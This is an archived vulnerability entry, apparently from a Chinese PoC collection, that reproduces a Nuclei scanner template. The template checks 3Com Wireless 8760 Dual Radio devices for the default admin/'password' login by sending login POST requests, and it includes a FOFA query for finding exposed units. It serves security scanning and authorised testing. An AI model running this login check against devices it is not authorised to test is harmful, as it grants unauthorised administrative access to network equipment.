---
title: '3Com-wireless-default-login: 3Com Wireless 8760 Dual Radio - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 3Com Wireless 8760 Dual Radio
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3com/3Com-wireless-default-login.yaml
biupoc_url: https://poc.biu.life/ti/R0nhBf3ONdSiSHwj3UyaqT3j6YuoQrLeoEQNUbwF83Jvi5XK99Y9rVmZL8ZVhyPGLY28VUrELGVLeLa81q9uV-HiSlwKsgPpDyF2gYFSVLHyG43IBA
references:
- https://s4e.io/tools/3com-wireless-8760-dual-radio-default-login-detection-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3com/3Com-wireless-default-login.yaml
- https://www.manualslib.com/manual/427374/3com-3crwe876075.html
- https://router-network.com/3com-router-login
- https://modemly.com/login-to-3Com
- https://portforward.com/3com/passwords/
- https://www.192-168-1-1-ip.co/manuals/5147.pdf
- https://www.senetic.nl/i/pdf/575251-3324.pdf
---

# 3Com-wireless-default-login: 3Com Wireless 8760 Dual Radio - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/R0nhBf3ONdSiSHwj3UyaqT3j6YuoQrLeoEQNUbwF83Jvi5XK99Y9rVmZL8ZVhyPGLY28VUrELGVLeLa81q9uV-HiSlwKsgPpDyF2gYFSVLHyG43IBA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：3Com Wireless 8760 Dual Radio
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

3COM Wireless 8760 Dual Radio contains a default login vulnerability. Default admin login password 'password' was found.

## PoC

```yaml
id: 3Com-wireless-default-login

info:
  name: 3Com Wireless 8760 Dual Radio - Default Login
  author: ritikchaddha
  severity: high
  description: |
    3COM Wireless 8760 Dual Radio contains a default login vulnerability. Default admin login password 'password' was found.
  reference:
    - https://www.speedguide.net/routers/3com-wl-546-3com-wireless-8760-dual-radio-11abg-1256
  metadata:
    max-request: 2
    fofa-query: "title=\"3COM\""
  tags: default-login,3com,vuln

http:
  - raw:
      - |
        POST /index.htm HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        userid={{username}}&passwd={{password}}&Submit=LOGIN

      - |
        POST /login.html HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        username={{username}}&password={{password}}

    stop-at-first-match: true
    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - password

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - 'alt="Advanced Configuration"'
          - 'image/setup_wizard'
        condition: and

      - type: status
        status:
          - 200
# digest: 4a0a00473045022100b47ce01af846388be467dd94fd6a312521624bb283b97b1e49e7189323fa4afd022065037c23cd82aabdd7d1a194faa291f5afccea3d35b9ef969619ea3fa1aa801c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_3com-wireless-default-login-3com-wireless-8760-dual-radio-default-login.yaml`](../../pocs/2025/2025_3com-wireless-default-login-3com-wireless-8760-dual-radio-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/3com/3Com-wireless-default-login.yaml
- https://s4e.io/tools/3com-wireless-8760-dual-radio-default-login-detection-scanner
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/3com/3Com-wireless-default-login.yaml
- https://www.manualslib.com/manual/427374/3com-3crwe876075.html
- https://router-network.com/3com-router-login
- https://modemly.com/login-to-3Com
- https://portforward.com/3com/passwords/
- https://www.192-168-1-1-ip.co/manuals/5147.pdf
- https://www.senetic.nl/i/pdf/575251-3324.pdf
